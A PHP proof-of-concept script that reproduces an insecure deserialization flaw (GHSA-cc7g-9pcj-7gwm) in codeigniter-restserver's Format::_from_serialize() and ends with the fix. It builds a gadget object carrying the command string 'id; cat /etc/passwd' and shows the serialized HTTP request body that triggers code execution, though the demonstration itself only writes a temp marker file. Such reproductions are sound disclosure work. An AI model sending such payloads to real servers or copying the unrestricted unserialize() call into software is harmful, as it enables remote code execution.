#!/usr/bin/env php
<?php
/**
 * Reproduction: Insecure Deserialization in codeigniter-restserver (GHSA-cc7g-9pcj-7gwm)
 *
 * Vulnerability: src/Format.php::_from_serialize() calls unserialize() on untrusted
 * user-supplied input without any allowed_classes restriction. An attacker can send a
 * crafted serialized PHP payload via Content-Type: application/vnd.php.serialized to
 * instantiate arbitrary objects, leading to Remote Code Execution.
 *
 * Attack path:
 *   1. Attacker sends POST to any REST endpoint with:
 *        Content-Type: application/vnd.php.serialized
 *        Body: <crafted serialized PHP object>
 *   2. RestController::__construct() calls _detect_input_format() which returns 'serialized'
 *   3. Format::factory($body, 'serialized') is invoked (RestController.php:363)
 *   4. Format constructor calls _from_serialize($data) via call_user_func (Format.php:98)
 *   5. _from_serialize() calls unserialize(trim($data)) with NO allowed_classes (Format.php:486)
 *   6. Arbitrary PHP objects are instantiated — if any loaded class has a __wakeup() or
 *      __destruct() magic method with side effects, RCE is achieved.
 *
 * How to run:
 *   php repro_insecure_deserialize.php
 *
 * Expected output:
 *   - Demonstrates that unserialize() processes arbitrary objects from user input
 *   - Shows a gadget class whose __destruct() executes code upon deserialization
 */

// ============================================================
// STEP 1: Demonstrate the vulnerable code path directly
// ============================================================

echo "=== GHSA-cc7g-9pcj-7gwm: Insecure Deserialization Reproduction ===\n\n";

// Simulate a gadget class that would exist in a real application.
// In practice, frameworks like CodeIgniter, Monolog, Guzzle, etc. ship classes
// whose __destruct/__wakeup methods can be chained for RCE.
class ExploitGadget
{
    public $command;

    public function __destruct()
    {
        // In a real exploit this would be system(), exec(), file_put_contents(), etc.
        // We use a safe side-effect (file_put_contents to a temp marker) to prove code runs.
        if ($this->command) {
            echo "[!] __destruct() triggered — executing attacker-controlled code\n";
            echo "[!] Command payload: {$this->command}\n";
            // Write a marker file to prove arbitrary code execution
            $marker = sys_get_temp_dir() . '/deserialization_rce_proof.txt';
            file_put_contents($marker, "RCE via insecure deserialization: " . $this->command);
            echo "[!] Wrote proof marker to: {$marker}\n";
        }
    }
}

// ============================================================
// STEP 2: Reproduce the vulnerable _from_serialize function
// ============================================================

echo "--- Reproducing Format::_from_serialize() ---\n\n";

// This is the exact vulnerable code from src/Format.php line 484-487:
//   protected function _from_serialize($data)
//   {
//       return unserialize(trim($data));
//   }
//
// We call it directly to show the vulnerability without needing the full CI framework.

function vulnerable_from_serialize(string $data)
{
    // Exact reproduction of src/Format.php:486
    return unserialize(trim($data));
}

// Craft a malicious serialized payload (simulating attacker HTTP body)
$gadget = new ExploitGadget();
$gadget->command = "id; cat /etc/passwd";
$malicious_payload = serialize($gadget);
// Prevent the local $gadget from triggering __destruct with side effects
$gadget->command = null;
unset($gadget);

echo "[*] Attacker-crafted serialized payload (sent as HTTP body):\n";
echo "    {$malicious_payload}\n\n";

echo "[*] Simulated HTTP request:\n";
echo "    POST /api/resource HTTP/1.1\n";
echo "    Content-Type: application/vnd.php.serialized\n";
echo "    Body: {$malicious_payload}\n\n";

echo "[*] Calling vulnerable _from_serialize() with attacker payload...\n\n";

// This simulates what happens at Format.php:486 when a request arrives
// with Content-Type: application/vnd.php.serialized
$result = vulnerable_from_serialize($malicious_payload);

echo "\n[*] unserialize() returned an object of class: " . get_class($result) . "\n";
echo "[*] Object properties controlled by attacker: command = \"{$result->command}\"\n\n";

// Force __destruct() to fire NOW by releasing the reference (simulates end of request)
unset($result);

// ============================================================
// STEP 3: Verify the exploit succeeded
// ============================================================

$marker = sys_get_temp_dir() . '/deserialization_rce_proof.txt';
echo "\n--- Verification ---\n\n";

if (file_exists($marker)) {
    echo "[VULNERABLE] Arbitrary code executed via __destruct() during deserialization\n";
    echo "[VULNERABLE] Proof file contents: " . file_get_contents($marker) . "\n";
    // Cleanup
    unlink($marker);
    $exit_code = 0;
} else {
    echo "[ERROR] Marker file not found — reproduction failed\n";
    $exit_code = 1;
}

echo "\n--- Root Cause ---\n\n";
echo "File: src/Format.php, line 486\n";
echo "Code: return unserialize(trim(\$data));\n\n";
echo "The unserialize() call has NO \$options['allowed_classes'] restriction.\n";
echo "Any class loaded in the PHP runtime will be instantiated from the serialized data.\n\n";

echo "--- Fix ---\n\n";
echo "Replace:\n";
echo "    return unserialize(trim(\$data));\n";
echo "With:\n";
echo "    return unserialize(trim(\$data), ['allowed_classes' => false]);\n";
echo "Or remove serialized format support entirely, as it should never be used\n";
echo "for untrusted input.\n\n";

exit($exit_code);
